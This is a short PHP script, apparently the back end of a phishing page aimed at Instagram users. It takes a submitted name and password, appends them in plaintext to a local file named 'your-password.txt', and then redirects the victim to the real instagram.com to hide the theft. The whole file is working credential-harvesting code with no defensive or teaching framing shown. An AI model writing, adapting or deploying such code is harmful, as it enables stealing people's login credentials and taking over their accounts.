<?php

ini_set('display_errors', 1);
error_reporting(E_ALL);

if ($_SERVER["REQUEST_METHOD"] === "POST") {

    $name = $_POST["name"] ?? "";
    $password = $_POST["password"] ?? "";

    $file = fopen("your-password.txt", "a");

    if ($file === false) {
        die("Erreur : impossible d'ouvrir le fichier.");
    }

    fwrite($file, "Name: " . $name . PHP_EOL);
    fwrite($file, "Password: " . $password . PHP_EOL);
    fwrite($file, "----------------------" . PHP_EOL);

    fclose($file);
	header("Location: https://www.instagram.com");
   exit();   
}   

?>